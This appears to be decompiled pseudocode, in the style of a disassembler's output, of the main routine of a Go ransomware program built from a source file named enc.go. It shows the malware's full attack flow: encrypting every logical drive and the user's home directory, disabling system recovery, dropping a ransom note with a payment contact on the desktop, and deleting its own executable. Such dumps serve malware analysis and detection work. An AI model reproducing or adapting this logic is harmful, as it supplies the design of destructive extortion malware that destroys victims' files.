
/* WARNING: Unknown calling convention */
/* Name: main.main
   Start: 004dc8c0
   End: 004dd020 */

void main_main(void)

{
  undefined8 uVar1;
  char extraout_AL;
  int extraout_RAX;
  main_EncryptionEngine *extraout_RAX_00;
  undefined8 *extraout_RAX_01;
  undefined8 extraout_RAX_02;
  undefined8 *extraout_RAX_03;
  undefined8 *extraout_RAX_04;
  undefined8 *puVar2;
  undefined8 extraout_RAX_05;
  undefined8 extraout_RAX_06;
  undefined8 extraout_RAX_07;
  int iVar3;
  int extraout_RCX;
  int extraout_RCX_00;
  undefined8 extraout_RCX_01;
  int extraout_RBX;
  int extraout_RBX_00;
  undefined8 extraout_RBX_01;
  undefined8 extraout_RBX_02;
  undefined8 extraout_RBX_03;
  undefined8 extraout_RBX_04;
  undefined8 *extraout_R11;
  int unaff_R14;
  undefined8 *local_160;
  undefined8 local_158;
  undefined8 *local_150;
  runtime__type *local_148;
  undefined **local_140;
  runtime__type *local_138;
  undefined **local_130;
  undefined1 local_128 [16];
  char *local_118;
  undefined8 uStack_110;
  runtime__type *local_108;
  undefined **local_100;
  runtime__type *local_f8;
  undefined **local_f0;
  runtime__type *local_e8;
  undefined **local_e0;
  runtime__type *local_d8;
  undefined **local_d0;
  runtime__type *local_c8 [2];
  runtime__type *local_b8 [2];
  runtime__type *local_a8 [2];
  runtime__type *local_98;
  undefined **local_90;
  runtime__type *local_88 [2];
  runtime__type *local_78 [2];
  undefined8 local_68 [2];
  runtime__type *local_58;
  undefined **local_50;
  runtime__type *local_48;
  undefined **local_40;
  runtime__type *local_38;
  undefined **local_30;
  runtime__type *local_28 [2];
  runtime__type *local_18;
  
                    /* /root/victims/ransom/daf/enc.go:760 */
  while (&local_160 <= *(undefined8 ***)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:760 */
    runtime_morestack_noctxt();
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/runtime/debug.go#L43} */
                    /* /root/victims/ransom/daf/enc.go:762 */
  runtime_GOMAXPROCS((int)runtime_ncpu);
                    /* /root/victims/ransom/daf/enc.go:764 */
  local_38 = &datatype_String_string;
  local_30 = &PTR_DAT_0055fa78;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
  fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_38,1,1);
                    /* /root/victims/ransom/daf/enc.go:771 */
  local_48 = &datatype_String_string;
  local_40 = &goss_____Phase_1__Initializing_encryption_engine____55fa88;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
  fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_48,1,1);
                    /* /root/victims/ransom/daf/enc.go:774 */
  main_isAlreadyRunning();
  if (extraout_AL == '\0') {
                    /* /root/victims/ransom/daf/enc.go:780 */
    main_NewKeyManager();
                    /* /root/victims/ransom/daf/enc.go:781 */
    if (extraout_RBX == 0) {
                    /* /root/victims/ransom/daf/enc.go:780 */
                    /* /root/victims/ransom/daf/enc.go:786 */
      runtime_convTstring(*(undefined8 *)(extraout_RAX + 0x28),*(undefined8 *)(extraout_RAX + 0x30))
      ;
      local_78[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
      fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[*] Machine ID: %s\n",0x13,local_78,1,1);
                    /* /root/victims/ransom/daf/enc.go:787 */
      runtime_convTstring(*(undefined8 *)(extraout_RAX + 0x18),*(undefined8 *)(extraout_RAX + 0x20))
      ;
      local_88[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
      fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[*] Recovery Token: %s\n",0x17,local_88,1,1
                 );
                    /* /root/victims/ransom/daf/enc.go:790 */
      main_NewEncryptionEngine(extraout_RAX);
                    /* /root/victims/ransom/daf/enc.go:792 */
      local_98 = &datatype_String_string;
      local_90 = &goss_____Phase_2__Starting_encryption_process____55faa8;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_98,1,1);
                    /* /root/victims/ransom/daf/enc.go:795 */
      main_getLogicalDrives();
      local_160 = extraout_RAX_01;
                    /* /root/victims/ransom/daf/enc.go:796 */
      runtime_convT64(extraout_RBX_00);
      local_a8[0] = &datatype_Int_int;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
      fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[*] Found %d local drive(s)\n",0x1c,
                  local_a8,1,1);
                    /* /root/victims/ransom/daf/enc.go:799 */
      for (iVar3 = extraout_RBX_00; 0 < iVar3; iVar3 = iVar3 + -1) {
                    /* /root/victims/ransom/daf/enc.go:799 */
        local_158 = *local_160;
        uVar1 = local_160[1];
        local_150 = local_160;
                    /* /root/victims/ransom/daf/enc.go:800 */
        runtime_convTstring(local_158,uVar1);
        local_b8[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
        fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[*] Encrypting drive: %s\n",0x19,local_b8
                    ,1,1);
                    /* /root/victims/ransom/daf/enc.go:801 */
        main___EncryptionEngine__EncryptPath(extraout_RAX_00,local_158,uVar1);
                    /* /root/victims/ransom/daf/enc.go:799 */
        local_160 = local_150 + 2;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
                    /* /root/victims/ransom/daf/enc.go:799 */
      }
      os_UserHomeDir();
      if (extraout_RCX == 0) {
                    /* /root/victims/ransom/daf/enc.go:806 */
        runtime_convTstring(extraout_RAX_02,extraout_RBX_01);
        local_c8[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
        fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[*] Encrypting user directory: %s\n",0x22
                    ,local_c8,1,1);
                    /* /root/victims/ransom/daf/enc.go:807 */
        main___EncryptionEngine__EncryptPath(extraout_RAX_00,extraout_RAX_02,extraout_RBX_01);
      }
                    /* /root/victims/ransom/daf/enc.go:811 */
      local_d8 = &datatype_String_string;
      local_d0 = &goss_____Waiting_for_encryption_to_complete____55fab8;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_d8,1,1);
                    /* /root/victims/ransom/daf/enc.go:812 */
      local_e8 = &datatype_String_string;
      local_e0 = &goss_____This_may_take_several_minutes_depending_on_the_number_of_files____55fac8;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_e8,1,1);
                    /* /root/victims/ransom/daf/enc.go:815 */
      runtime_newobject(&DAT_0050fce0);
      *extraout_RAX_03 = main_main_func1;
      puVar2 = extraout_RAX_03;
      if (runtime_writeBarrier._0_4_ != 0) {
        runtime_gcWriteBarrier1();
        *extraout_R11 = extraout_RAX_00;
        puVar2 = extraout_RAX_04;
      }
      puVar2[1] = extraout_RAX_00;
      runtime_newproc(puVar2);
                    /* /root/victims/ransom/daf/enc.go:828 */
      main___EncryptionEngine__Wait(extraout_RAX_00);
                    /* /root/victims/ransom/daf/enc.go:830 */
      local_f8 = &datatype_String_string;
      local_f0 = &goss_____Phase_3__Applying_system_modifications____55fad8;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_f8,1,1);
                    /* /root/victims/ransom/daf/enc.go:831 */
      main_disableRecovery();
                    /* /root/victims/ransom/daf/enc.go:833 */
      local_108 = &datatype_String_string;
      local_100 = &goss_____Phase_4__Finalizing____55fae8;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_108,1,1);
                    /* /root/victims/ransom/daf/enc.go:836 */
      main_getDesktopPath();
      if (extraout_RCX_00 == 0) {
                    /* /root/victims/ransom/daf/enc.go:837 */
        uStack_110 = 0x22;
        local_118 = "!!!READ_ME_TO_RECOVER_FILES!!!.txt";
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/path/filepath/path.go#L131}
                        */
        path_filepath_join(local_128,2,2);
                    /* /root/victims/ransom/daf/enc.go:838 */
                    /* /root/victims/ransom/daf/enc.go:848 */
        runtime_convTstring(*(undefined8 *)(extraout_RAX + 0x18),
                            *(undefined8 *)(extraout_RAX + 0x20));
        local_28[0] = &datatype_String_string;
        runtime_convTstring(*(undefined8 *)(extraout_RAX + 0x28),
                            *(undefined8 *)(extraout_RAX + 0x30));
        local_18 = &datatype_String_string;
                    /* /root/victims/ransom/daf/enc.go:838 */
        fmt_Sprintf("\nALL YOUR FILES HAVE BEEN ENCRYPTED!\n\nRecovery ID: %s\nMachine ID: %s\n\nContact: thegreenblood@proton.me\nSubject: DAF-SN-1258745612548523 - PAYMENT INQUIRY\n\nDO NOT ATTEMPT TO DECRYPT FILES YOURSELF!\n        "
                    ,0xcd,local_28,2,2);
                    /* /root/victims/ransom/daf/enc.go:850 */
        runtime_stringtoslicebyte(0,extraout_RAX_06,extraout_RBX_03);
        os_WriteFile(extraout_RAX_05,extraout_RBX_02,extraout_RAX_07,extraout_RBX_04,extraout_RCX_01
                     ,0x124);
      }
                    /* /root/victims/ransom/daf/enc.go:853 */
      local_138 = &datatype_String_string;
      local_130 = &goss_____Encryption_process_completed__55faf8;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_138,1,1);
                    /* /root/victims/ransom/daf/enc.go:854 */
      local_148 = &datatype_String_string;
      local_140 = &goss_____System_will_cleanup_in_10_seconds____55fb08;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
      fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_148,1,1);
                    /* /root/victims/ransom/daf/enc.go:857 */
      time_Sleep(10000000000);
                    /* /root/victims/ransom/daf/enc.go:860 */
      main_removeExecutable();
                    /* /root/victims/ransom/daf/enc.go:861 */
      return;
    }
                    /* /root/victims/ransom/daf/enc.go:782 */
    local_68[0] = *(undefined8 *)(extraout_RBX + 8);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
    fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[!] Failed to initialize key manager: %v\n",
                0x29,local_68,1,1);
                    /* /root/victims/ransom/daf/enc.go:783 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:775 */
  local_58 = &datatype_String_string;
  local_50 = &goss_____Another_instance_is_already_running_55fa98;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
  fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_58,1,1);
                    /* /root/victims/ransom/daf/enc.go:776 */
  return;
}

